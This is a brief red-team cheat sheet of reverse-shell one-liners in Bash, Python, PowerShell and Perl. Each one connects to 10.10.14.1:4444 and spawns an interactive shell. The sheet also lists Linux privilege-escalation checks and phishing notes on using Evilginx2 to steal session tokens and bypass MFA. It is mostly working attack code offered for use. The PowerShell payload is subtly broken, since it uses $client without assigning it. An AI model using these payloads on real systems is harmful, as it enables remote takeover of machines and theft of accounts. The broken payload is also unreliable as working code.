# Red Team

## Reverse Shell Payloads

### Bash
```bash
bash -i >& /dev/tcp/10.10.14.1/4444 0>&1
```

### Python
```python
python3 -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("10.10.14.1",4444));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call(["/bin/sh","-i"])'
```

### PowerShell
```powershell
powershell -NoP -NonI -W Hidden -Exec Bypass -Command "New-Object System.Net.Sockets.TCPClient('10.10.14.1',4444);$stream=$client.GetStream();[byte[]]$bytes=0..65535|%{0};while(($i=$stream.Read($bytes,0,$bytes.Length)) -ne 0){;$data=(New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0,$i);$sendback=(iex $data 2>&1|Out-String);$sendback2=$sendback+'PS '+(pwd).Path+'> ';$sendbyte=([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()};$client.Close()"
```

### Perl
```perl
perl -e 'use Socket;$i="10.10.14.1";$p=4444;socket(S,PF_INET,SOCK_STREAM,getprotobyname("tcp"));if(connect(S,sockaddr_in($p,inet_aton($i)))){open(STDIN,">&S");open(STDOUT,">&S");open(STDERR,">&S");exec("/bin/sh -i");};'
```

## Privilege Escalation Quick Check

```bash
# SUID
find / -perm -4000 2>/dev/null

# Cron
cat /etc/crontab
ls -la /etc/cron.*

# Sudo
sudo -l

# Capabilities
getcap -r / 2>/dev/null

# Kernel
uname -a
```

## Phishing / Pretexting Notes

- GoPhish for campaign management
- Evilginx2 for MFA bypass (session token theft)
- Pretexting: verify target's tech stack via job postings